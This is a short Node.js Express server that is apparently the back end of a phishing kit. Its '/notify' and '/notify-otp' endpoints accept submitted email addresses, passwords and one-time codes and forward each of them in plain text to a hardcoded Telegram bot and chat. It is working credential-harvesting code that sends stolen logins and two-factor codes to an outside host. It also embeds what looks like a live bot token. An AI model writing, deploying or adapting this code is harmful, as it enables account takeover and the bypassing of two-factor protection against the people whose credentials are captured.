const express = require('express');
const fetch = require('node-fetch');
const bodyParser = require('body-parser');

const app = express();
const PORT = process.env.PORT || 3000;

// Replace with your Telegram bot token and chat ID
const botToken = "8398443229:AAHMzPEOFmDfgp7efitgWgVww7f0a-ZotDY"; // Replace with your actual bot token
const chatId = "7912960401"; // Replace with your actual chat ID

app.use(bodyParser.json());

// Simple GET route for root URL
app.get('/', (req, res) => {
    res.send('Server is running. Use POST /notify to send notifications.');
});

// Endpoint to handle login notifications
app.post('/notify', async(req, res) => {
    const { email, password } = req.body;
    const message = `🔐 *Login Attempt Detected!*\n\n📧 Email: *${email}*\n🔑 Password: *${password}*`;

    try {
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' })
        });
        res.status(200).send('Notification sent!');
    } catch (error) {
        console.error("Error sending Telegram notification:", error);
        res.status(500).send('Error sending notification');
    }
});

app.listen(PORT, () => {
    console.log(`Server is running on http://localhost:${PORT}`);
});

// Endpoint to handle OTP notifications
app.post('/notify-otp', async(req, res) => {
    const { otp } = req.body;
    const message = `🔐 *User Entered OTP:*\n\n📌 OTP: *${otp}*`;

    try {
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' })
        });
        res.status(200).json({ status: 'success', message: 'OTP sent to Telegram!' });
    } catch (error) {
        console.error("Error sending OTP:", error);
        res.status(500).json({ status: 'error', message: 'Failed to send OTP.' });
    }
});